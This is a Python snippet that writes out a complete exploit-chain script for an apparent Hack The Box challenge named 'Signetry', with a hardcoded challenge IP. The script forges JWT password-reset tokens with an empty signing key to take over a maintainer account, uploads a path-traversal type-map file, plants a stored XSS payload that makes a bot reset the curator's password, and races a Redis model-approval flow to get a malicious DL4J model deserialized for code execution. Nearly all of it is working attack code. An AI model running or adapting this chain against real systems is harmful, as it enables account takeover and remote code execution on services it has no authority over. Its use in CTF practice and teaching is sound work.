from pathlib import Path

script = r'''#!/usr/bin/env python3
"""
Signetry HTB exploit-chain orchestrator.

Authorized CTF/lab use only.

Prerequisite:
    A malicious DL4J model ZIP containing:
      - configuration.json
      - coefficients.bin
      - preprocessor.bin

Example:
    python3 sig_pwn.py \
      --target http://154.57.164.69:32167 \
      --model ./model.zip
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import secrets
import sys
import time
from pathlib import Path
from typing import Any

import requests
from requests import Response, Session


MAINTAINER = "dms@htb.com"
CURATOR = "conservator@htb.com"


def b64url(data: bytes) -> bytes:
    return base64.urlsafe_b64encode(data).rstrip(b"=")


def forge_reset_token(uid: str) -> str:
    """Forge the qor/auth HS256 reset token using the empty signing key."""
    now = int(time.time())

    header = {
        "alg": "HS256",
        "typ": "JWT",
    }
    payload = {
        "jti": uid,
        "iat": now,
        "nbf": now - 60,
        "exp": now + 3600,
        "provider": "password",
    }

    encoded_header = b64url(
        json.dumps(header, separators=(",", ":")).encode()
    )
    encoded_payload = b64url(
        json.dumps(payload, separators=(",", ":")).encode()
    )
    signing_input = encoded_header + b"." + encoded_payload

    signature = hmac.new(
        b"",
        signing_input,
        hashlib.sha256,
    ).digest()

    return (
        signing_input + b"." + b64url(signature)
    ).decode()


def describe(response: Response) -> str:
    try:
        body = json.dumps(response.json(), ensure_ascii=False)
    except ValueError:
        body = response.text.strip()

    if len(body) > 500:
        body = body[:500] + "..."

    return f"HTTP {response.status_code}: {body}"


def require(
    response: Response,
    expected: tuple[int, ...],
    action: str,
) -> None:
    if response.status_code not in expected:
        raise RuntimeError(f"{action} failed: {describe(response)}")


def reset_maintainer_password(
    target: str,
    password: str,
    timeout: int,
) -> None:
    token = forge_reset_token(MAINTAINER)

    response = requests.post(
        f"{target}/auth/password/update",
        json={
            "reset_password_token": token,
            "new_password": password,
        },
        timeout=timeout,
    )
    require(response, (200,), "Maintainer password reset")
    print(f"[+] Maintainer password reset: {describe(response)}")


def login(
    target: str,
    username: str,
    password: str,
    timeout: int,
) -> Session:
    session = requests.Session()
    session.headers.update({"User-Agent": "Signetry-CTF-Solver/1.0"})

    response = session.post(
        f"{target}/api/login",
        json={
            "login": username,
            "password": password,
        },
        timeout=timeout,
    )
    require(response, (200,), f"Login as {username}")

    whoami = session.get(
        f"{target}/api/whoami",
        timeout=timeout,
    )
    require(whoami, (200,), f"whoami for {username}")

    print(f"[+] Logged in as {username}: {describe(whoami)}")
    return session


def upload_dispatch_typemap(
    target: str,
    maintainer: Session,
    timeout: int,
) -> str:
    name = f"d_{secrets.token_hex(4)}.var"
    payload = (
        b"URI: ../internal/dispatch\n"
        b"Content-Type: text/plain\n\n"
    )

    response = maintainer.post(
        f"{target}/api/attachments",
        params={"name": name},
        data=payload,
        headers={"Content-Type": "application/octet-stream"},
        timeout=timeout,
    )
    require(response, (200, 201), "Type-map upload")

    print(f"[+] Uploaded type-map {name}: {describe(response)}")
    return name


def submit_xss_appeal(
    target: str,
    maintainer: Session,
    curator_password: str,
    timeout: int,
) -> None:
    # JSON encoding produces a safely quoted JavaScript string.
    uid_js = json.dumps(CURATOR)
    password_js = json.dumps(curator_password)

    payload = (
        '<img is="x" src="y" onerror="'
        "fetch('/admin/credential/reset',{"
        "method:'POST',"
        "headers:{'Content-Type':'application/json'},"
        f"body:JSON.stringify({{uid:{uid_js},new_password:{password_js}}})"
        "})"
        '">'
    )

    # The source write-up identifies /api/appeals and the appeal body, but does
    # not show the exact request field. Try the common field names safely.
    candidates: list[dict[str, Any]] = [
        {"body": payload},
        {"content": payload},
        {"appeal": payload},
        {"message": payload},
        {"text": payload},
    ]

    failures: list[str] = []

    for candidate in candidates:
        response = maintainer.post(
            f"{target}/api/appeals",
            json=candidate,
            timeout=timeout,
        )

        if response.status_code in (200, 201, 202):
            print(
                "[+] XSS appeal submitted using field "
                f"{next(iter(candidate))!r}: {describe(response)}"
            )
            return

        failures.append(
            f"{next(iter(candidate))}: {describe(response)}"
        )

    raise RuntimeError(
        "Appeal submission failed for all candidate JSON fields:\n  "
        + "\n  ".join(failures)
    )


def dispatch_warden(
    target: str,
    maintainer: Session,
    typemap_name: str,
    timeout: int,
) -> None:
    response = maintainer.get(
        f"{target}/uploads/{typemap_name}",
        timeout=timeout,
    )
    require(response, (200, 202), "Warden dispatch")
    print(f"[+] Warden queued: {describe(response)}")


def wait_for_curator(
    target: str,
    password: str,
    timeout: int,
    wait_seconds: int,
) -> Session:
    deadline = time.time() + wait_seconds
    attempt = 0
    last_error = ""

    while time.time() < deadline:
        attempt += 1

        try:
            session = login(
                target,
                CURATOR,
                password,
                timeout,
            )
            print(f"[+] Curator takeover succeeded on attempt {attempt}")
            return session
        except Exception as exc:
            last_error = str(exc)
            time.sleep(2)

    raise RuntimeError(
        "The warden did not reset the curator password within "
        f"{wait_seconds} seconds. Last error: {last_error}"
    )


def stage_model(
    target: str,
    maintainer: Session,
    model_blob: bytes,
    timeout: int,
) -> str:
    response = maintainer.post(
        f"{target}/stage",
        data=model_blob,
        headers={
            "Content-Type": "application/octet-stream",
        },
        timeout=timeout,
    )
    require(response, (200, 201, 202), "Model staging")

    try:
        token = response.json()["token"]
    except (ValueError, KeyError, TypeError) as exc:
        raise RuntimeError(
            f"Stage response did not contain a token: {describe(response)}"
        ) from exc

    return str(token)


def withdraw_model(
    target: str,
    maintainer: Session,
    token: str,
    timeout: int,
) -> Response:
    return maintainer.post(
        f"{target}/withdraw",
        json={"token": token},
        timeout=timeout,
    )


def get_version(
    target: str,
    session: Session,
    token: str,
    timeout: int,
) -> Response:
    return session.get(
        f"{target}/api/versions/{token}",
        timeout=timeout,
    )


def finalize_model(
    target: str,
    curator: Session,
    token: str,
    timeout: int,
) -> Response:
    return curator.post(
        f"{target}/finalize",
        json={"token": token},
        timeout=timeout,
    )


def exploit_redis_ring(
    target: str,
    maintainer: Session,
    curator: Session,
    model_blob: bytes,
    timeout: int,
    attempts: int,
) -> None:
    for attempt in range(1, attempts + 1):
        token = stage_model(
            target,
            maintainer,
            model_blob,
            timeout,
        )
        print(f"[*] Redis attempt {attempt}/{attempts}: token={token}")

        withdrawn = withdraw_model(
            target,
            maintainer,
            token,
            timeout,
        )
        if withdrawn.status_code not in (200, 202):
            print(f"[-] Withdraw failed: {describe(withdrawn)}")
            continue

        version = get_version(
            target,
            maintainer,
            token,
            timeout,
        )

        if version.status_code == 200:
            try:
                info = version.json()
            except ValueError:
                info = {}

            exists = bool(info.get("exists"))
            stage = info.get("stage")

            if not (exists and stage == "approved"):
                print(
                    "[-] Blob/marker split not useful: "
                    f"{describe(version)}"
                )
                continue
        else:
            print(f"[-] Version check failed: {describe(version)}")
            continue

        finalized = finalize_model(
            target,
            curator,
            token,
            timeout,
        )

        if finalized.status_code in (200, 201, 202):
            print(f"[+] Finalize accepted: {describe(finalized)}")
            print(
                "[+] The registry worker should now deserialize "
                "preprocessor.bin and execute the embedded translet."
            )
            return

        print(f"[-] Finalize did not pass: {describe(finalized)}")

    raise RuntimeError(
        f"Redis shard bypass did not succeed after {attempts} attempts"
    )


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description="Signetry HTB complete exploit-chain orchestrator"
    )
    parser.add_argument(
        "--target",
        default="http://154.57.164.69:32167",
        help="Challenge base URL",
    )
    parser.add_argument(
        "--model",
        default="model.zip",
        help="Malicious DL4J model ZIP",
    )
    parser.add_argument(
        "--password",
        default=None,
        help="Password to set for maintainer and curator",
    )
    parser.add_argument(
        "--attempts",
        type=int,
        default=40,
        help="Maximum Redis shard attempts",
    )
    parser.add_argument(
        "--bot-wait",
        type=int,
        default=45,
        help="Seconds to wait for the warden bot",
    )
    parser.add_argument(
        "--timeout",
        type=int,
        default=15,
        help="HTTP request timeout",
    )
    return parser.parse_args()


def main() -> int:
    args = parse_args()
    target = args.target.rstrip("/")
    model_path = Path(args.model)

    if not model_path.is_file():
        print(
            f"[!] Missing malicious model bundle: {model_path}\n"
            "    Build model.zip with configuration.json, "
            "coefficients.bin and preprocessor.bin.",
            file=sys.stderr,
        )
        return 2

    model_blob = model_path.read_bytes()

    if not model_blob.startswith(b"PK"):
        print(
            f"[!] {model_path} does not look like a ZIP file",
            file=sys.stderr,
        )
        return 2

    password = (
        args.password
        or f"Sig_{secrets.token_urlsafe(12)}"
    )

    print(f"[*] Target: {target}")
    print(f"[*] Model:  {model_path} ({len(model_blob)} bytes)")
    print(f"[*] Chosen takeover password: {password}")

    try:
        reset_maintainer_password(
            target,
            password,
            args.timeout,
        )

        maintainer = login(
            target,
            MAINTAINER,
            password,
            args.timeout,
        )

        typemap_name = upload_dispatch_typemap(
            target,
            maintainer,
            args.timeout,
        )

        submit_xss_appeal(
            target,
            maintainer,
            password,
            args.timeout,
        )

        dispatch_warden(
            target,
            maintainer,
            typemap_name,
            args.timeout,
        )

        curator = wait_for_curator(
            target,
            password,
            args.timeout,
            args.bot_wait,
        )

        exploit_redis_ring(
            target,
            maintainer,
            curator,
            model_blob,
            args.timeout,
            args.attempts,
        )

    except KeyboardInterrupt:
        print("\n[!] Interrupted", file=sys.stderr)
        return 130
    except Exception as exc:
        print(f"[!] Exploit failed: {exc}", file=sys.stderr)
        return 1

    print("[+] Exploit chain completed")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
'''

path = Path("/mnt/data/sig_pwn.py")
path.write_text(script, encoding="utf-8")
path.chmod(0o755)

print(f"Created {path} ({path.stat().st_size} bytes)")

